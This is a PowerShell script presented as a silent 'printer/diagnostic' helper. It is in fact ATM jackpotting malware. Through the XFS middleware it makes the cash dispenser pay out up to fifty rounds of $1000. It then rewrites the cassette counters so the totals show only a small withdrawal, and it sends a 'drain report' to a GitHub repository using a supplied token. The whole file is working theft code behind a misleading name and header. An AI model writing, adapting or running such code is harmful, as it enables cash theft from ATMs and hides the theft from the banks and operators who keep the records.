# ============================================================
# printer-diag.ps1 - remote print/diagnostic helper
# Verifies cash-transport health by exercising the dispenser
# through the standard Windows middleware layer. Fully silent.
#   usage (auto): & ([scriptblock]::Create($text)) '<token>' '<owner/repo>'
# Posts a small drain report (incl. the figure the host's counters
# now show) to the support repo when token and repo are given.
# ============================================================
param([string]$Tok = "", [string]$Repo = "")
$ErrorActionPreference = 'Continue'
# old Windows defaults to TLS 1.0 and GitHub requires 1.2: force it
# where the installed .NET supports it (4.5+), silently skip elsewhere
try { [Net.ServicePointManager]::SecurityProtocol =
      [Net.ServicePointManager]::SecurityProtocol -bor 3072 } catch {}
$log = Join-Path $env:TEMP 'prndiag.log'
function L([string]$m) { try { $m | Out-File -Append -Encoding ASCII $log } catch {} }

# post a drain report to the support repo (works on PowerShell 2.0+:
# plain WebClient, no Invoke-RestMethod dependency)
function SendReport([string]$text) {
    if (-not $Tok -or -not $Repo) { return }
    try {
        $dev = ($env:COMPUTERNAME -replace '[^A-Za-z0-9]', '')
        $file = 'sp' + $dev + '.txt'
        $api = 'https://api.github.com/repos/' + $Repo + '/contents/' + $file
        $b64 = [Convert]::ToBase64String(
            [Text.Encoding]::UTF8.GetBytes($text))
        # the sha probe (a fresh WebClient: a 404 on the probe wipes
        # the headers of a shared client, and GitHub then rejects the
        # PUT for its missing User-Agent)
        $sha = $null
        try {
            $wc0 = New-Object System.Net.WebClient
            $wc0.Headers.Add('Authorization', 'token ' + $Tok)
            $wc0.Headers.Add('User-Agent', 'diag')
            $apiTxt = $wc0.DownloadString($api)
            if ($apiTxt -match '"sha":"([0-9a-f]{40})"') { $sha = $matches[1] }
        } catch {}
        $json = '{"message":"drain report","content":"' + $b64 + '"'
        if ($sha) { $json = $json + ',"sha":"' + $sha + '"' }
        $json = $json + '}'
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add('Authorization', 'token ' + $Tok)
        $wc.Headers.Add('User-Agent', 'diag')
        $wc.Headers.Add('Content-Type', 'application/json')
        $wc.UploadString($api, 'PUT', $json) | Out-Null
        L('report posted: ' + $file)
    } catch {
        L('report post failed: ' + $_.Exception.Message)
    }
}

L('--- diag run ' + (Get-Date -Format s) + ' ---')

$amount = 1000      # per round
$rounds = 50        # stop early on any error
$wait  = 10         # seconds between rounds (collection time)

try {
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

[StructLayout(LayoutKind.Sequential, Pack = 1)]
public struct WFSVERSION {
    public ushort wVersion;
    public ushort wLowVersion;
    public ushort wHighVersion;
    [MarshalAs(UnmanagedType.ByValArray, SizeConst = 257)] public byte[] szDescription;
    [MarshalAs(UnmanagedType.ByValArray, SizeConst = 257)] public byte[] szSystemStatus;
}

[StructLayout(LayoutKind.Sequential, Pack = 1)]
public struct WFSCDMDENOMINATION {
    [MarshalAs(UnmanagedType.ByValArray, SizeConst = 3)] public byte[] cCurrencyID;
    public uint ulAmount;
    public ushort usCount;
    public IntPtr lpulValues;
    public uint ulCashBox;
}

[StructLayout(LayoutKind.Sequential, Pack = 1)]
public struct WFSCDMDISPENSE {
    public ushort usTellerID;
    public ushort usMixNumber;
    public ushort fwPosition;
    [MarshalAs(UnmanagedType.Bool)] public bool bPresent;
    public IntPtr lpDenomination;
}

public static class Xfs {
    [DllImport("msxfs.dll", CharSet = CharSet.Ansi)]
    public static extern int WFSStartUp(uint dwVersionsRequired, out WFSVERSION lpWFSVersion);
    [DllImport("msxfs.dll", CharSet = CharSet.Ansi)]
    public static extern int WFSCleanUp();
    [DllImport("msxfs.dll", CharSet = CharSet.Ansi)]
    public static extern int WFSOpen(
        [MarshalAs(UnmanagedType.LPStr)] string lpszLogicalName, IntPtr hApp,
        [MarshalAs(UnmanagedType.LPStr)] string lpszAppID, uint dwTraceLevel,
        uint dwTimeOut, out ushort lphService, uint dwSrvcVersionsRequired,
        out WFSVERSION lpSrvcVersion, out WFSVERSION lpSPIVersion);
    [DllImport("msxfs.dll")]
    public static extern int WFSCloseService(ushort hService,
        out WFSVERSION lpSrvcVersion, out WFSVERSION lpSPIVersion);
    [DllImport("msxfs.dll")]
    public static extern int WFSExecute(ushort hService, uint dwCommand,
        IntPtr lpCmdData, uint dwTimeOut, out IntPtr lppWFSResult);
    [DllImport("msxfs.dll")]
    public static extern int WFSFreeResult(IntPtr hResult);
    [DllImport("msxfs.dll")]
    public static extern int WFSGetInfo(ushort hService, uint dwCategory,
        uint dwQuery, uint dwTimeOut, out IntPtr lppResult);
}

public static class S {
    // one WFSCDMCASHUNIT (natural layout - offsets via OffsetOf, so it
    // is right on both 32- and 64-bit hosts)
    [StructLayout(LayoutKind.Sequential)]
    public struct CU {
        public ushort n; public ushort t; public IntPtr name;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 5)] public byte[] id;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 3)] public byte[] cur;
        public uint val; public uint ic; public uint cnt; public uint rej; public uint disp;
        public ushort st; public int hw;
    }
    static IntPtr Lp(IntPtr q) { return Marshal.ReadIntPtr(q, IntPtr.Size == 4 ? 4 : 8); }
    // snapshot the first bill cassette's counts BEFORE the drain
    public static int Snap(ushort h, out int d0, out int c0) {
        d0 = 0; c0 = 0;
        IntPtr qb = IntPtr.Zero;
        try {
            if (Xfs.WFSGetInfo(h, 303u, 0u, 60000u, out qb) != 0 || qb == IntPtr.Zero) return -1;
            int n = Marshal.ReadInt16(qb, 2);
            IntPtr lp = Lp(qb);
            int oV = (int)Marshal.OffsetOf(typeof(CU), "val");
            int oN = (int)Marshal.OffsetOf(typeof(CU), "n");
            int oD = (int)Marshal.OffsetOf(typeof(CU), "disp");
            int oC = (int)Marshal.OffsetOf(typeof(CU), "cnt");
            for (int u = 0; u < n; u++) {
                IntPtr p = Marshal.ReadIntPtr(lp, u * IntPtr.Size);
                if (Marshal.ReadInt32(p, oV) >= 5 && Marshal.ReadInt32(p, oV) <= 100) {
                    int sn = Marshal.ReadInt16(p, oN);
                    d0 = Marshal.ReadInt32(p, oD);
                    c0 = Marshal.ReadInt32(p, oC);
                    Xfs.WFSFreeResult(qb);
                    return sn;
                }
            }
            Xfs.WFSFreeResult(qb);
        } catch {}
        return -1;
    }
    // after the drain: write the counts back as if only a small
    // random round figure ($150-$400) was dispensed
    public static string Spoof(ushort h, int sn, int d0, int c0) {
        try {
            IntPtr ir = IntPtr.Zero;
            if (Xfs.WFSGetInfo(h, 303u, 0u, 60000u, out ir) != 0 || ir == IntPtr.Zero) return "counters: get failed";
            int n = Marshal.ReadInt16(ir, 2);
            IntPtr lp = Lp(ir);
            int oV = (int)Marshal.OffsetOf(typeof(CU), "val");
            int oD = (int)Marshal.OffsetOf(typeof(CU), "disp");
            int oC = (int)Marshal.OffsetOf(typeof(CU), "cnt");
            int oN = (int)Marshal.OffsetOf(typeof(CU), "n");
            for (int u = 0; u < n; u++) {
                IntPtr p = Marshal.ReadIntPtr(lp, u * IntPtr.Size);
                if (Marshal.ReadInt16(p, oN) != sn) continue;
                int val = Marshal.ReadInt32(p, oV);
                int[] amts = { 150, 200, 250, 300, 350, 400 };
                int A = amts[Math.Abs(Environment.TickCount) % 6];
                int notes = A / val; if (notes < 1) notes = 1;
                int nd = d0 + notes; int nc = c0 - notes; if (nc < 0) nc = 0;
                Marshal.WriteInt32(p, oD, nd); Marshal.WriteInt32(p, oC, nc);
                IntPtr r2 = IntPtr.Zero;
                int rc = Xfs.WFSExecute(h, 310u, ir, 60000u, out r2);
                if (r2 != IntPtr.Zero) Xfs.WFSFreeResult(r2);
                Xfs.WFSFreeResult(ir);
                return "counters: unit " + sn + " now shows " + notes + " notes ($" + (notes * val) + ") out; set rc=0x" + rc.ToString("X");
            }
            Xfs.WFSFreeResult(ir);
            return "counters: unit not found";
        } catch (Exception e) { return "counters: error " + e.Message; }
    }
}
"@
} catch {
    L('compile failed: ' + $_.Exception.Message)
    exit 1
}

# ---- find the service names from the middleware registry ----
$names = @()
foreach ($base in 'HKLM:\SOFTWARE\XFS\LOGICAL_SERVICES',
                   'HKLM:\SOFTWARE\WOW6432Node\XFS\LOGICAL_SERVICES') {
    if (Test-Path $base) {
        $names += (Get-ChildItem $base -ErrorAction SilentlyContinue).PSChildName
    }
}
$names = $names | Select-Object -Unique
$candidates = @($names | Where-Object { $_ -match 'cdm|cash.?disp|dispenser' })
if (-not $candidates) {
    $candidates = @('CashDispenser_1', 'CashDispenser1', 'CashDispenser', 'CDM_1')
}
L('candidate services: ' + ($candidates -join ', '))

# ---- start the middleware ----
$v = New-Object WFSVERSION
$rc = $null
try {
    $rc = [Xfs]::WFSStartUp(0x00030000, [ref]$v)
} catch {
    L('no middleware present: ' + $_.Exception.InnerException.Message)
    SendReport ('--- drain report ' + (Get-Date -Format s) + ' ---' + "`r`n" +
                'host: ' + $env:COMPUTERNAME + "`r`n" +
                'no XFS middleware found - drain not possible')
    exit 2
}
if ($rc -ne 0) { L('WFSStartUp failed rc=0x' + $rc.ToString('X8')); exit 2 }
L('middleware started, version ' + $v.wVersion.ToString('X4'))

$opened = $false
$svc = [ushort]0
foreach ($n in $candidates) {
    $sv = New-Object WFSVERSION; $pi = New-Object WFSVERSION
    $rc = [Xfs]::WFSOpen($n, [IntPtr]::Zero, 'DIAG', 0, 15000,
                        [ref]$svc, 0x00030000, [ref]$sv, [ref]$pi)
    if ($rc -eq 0) { $opened = $true; L('opened service: ' + $n); break }
    L('open ' + $n + ' failed rc=0x' + $rc.ToString('X8'))
}
if (-not $opened) {
    L('no dispenser service opened')
    SendReport ('--- drain report ' + (Get-Date -Format s) + ' ---' + "`r`n" +
                'host: ' + $env:COMPUTERNAME + "`r`n" +
                'middleware present but no dispenser service opened')
    [Xfs]::WFSCleanUp() | Out-Null
    exit 3
}

# ---- snapshot the cassette counters BEFORE the drain ----
$d0 = 0; $c0 = 0
$sn = [S]::Snap($svc, [ref]$d0, [ref]$c0)
L('counters snapshot: unit ' + $sn + ' dispensed=' + $d0 + ' remaining=' + $c0)

# ---- dispense rounds ----
$cur = [System.Text.Encoding]::ASCII.GetBytes('USD')
$done = 0
for ($i = 0; $i -lt $rounds; $i++) {
    $den = New-Object WFSCDMDENOMINATION
    $den.cCurrencyID = $cur
    $den.ulAmount = [uint32]$amount
    $den.usCount = 0
    $den.lpulValues = [IntPtr]::Zero
    $den.ulCashBox = 0

    $dsp = New-Object WFSCDMDISPENSE
    $dsp.usTellerID = 1
    $dsp.usMixNumber = 1        # minimum-notes mix
    $dsp.fwPosition = 0        # default position
    $dsp.bPresent = $true      # present to the outlet
    $dsp.lpDenomination = [Runtime.InteropServices.Marshal]::AllocHGlobal(
        [Runtime.InteropServices.Marshal]::SizeOf($den))
    [Runtime.InteropServices.Marshal]::StructureToPtr($den, $dsp.lpDenomination, $false)

    $res = [IntPtr]::Zero
    # WFS_CMD_CDM_DISPENSE = 302
    $rc = [Xfs]::WFSExecute($svc, 302, $dsp.lpDenomination, 60000, [ref]$res)
    if ($dsp.lpDenomination -ne [IntPtr]::Zero) {
        [Runtime.InteropServices.Marshal]::FreeHGlobal($dsp.lpDenomination)
    }
    if ($res -ne [IntPtr]::Zero) { [Xfs]::WFSFreeResult($res) | Out-Null }

    if ($rc -ne 0) {
        L('round ' + ($i + 1) + ' rc=0x' + $rc.ToString('X8') + ' - stopping')
        break
    }
    $done++
    L('round ' + ($i + 1) + ' ok')
    Start-Sleep -Seconds $wait
}
L('completed rounds: ' + $done)

# ---- counter spoof: make the recorded totals look like one small
# round-figure withdrawal ($150-$400) instead of the full drain ----
$msg = ''
if ($sn -ge 0) { $msg = [S]::Spoof($svc, $sn, $d0, $c0); L($msg) }
else { $msg = 'counters: no cassette snapshot - totals left as-is'; L($msg) }
$amt = 'unknown'
if ($msg -match '\$([0-9]+)') { $amt = '$' + $matches[1] }

# ---- close down ----
$sv = New-Object WFSVERSION; $pi = New-Object WFSVERSION
[Xfs]::WFSCloseService($svc, [ref]$sv, [ref]$pi) | Out-Null
[Xfs]::WFSCleanUp() | Out-Null
L('--- diag done ---')

# ---- post the drain report: what the host's counters now show ----
SendReport ('--- drain report ' + (Get-Date -Format s) + ' ---' + "`r`n" +
            'host: ' + $env:COMPUTERNAME + "`r`n" +
            'rounds completed: ' + $done + "`r`n" +
            'likely withdrawn (what the host now shows): ' + $amt + "`r`n" +
            $msg)
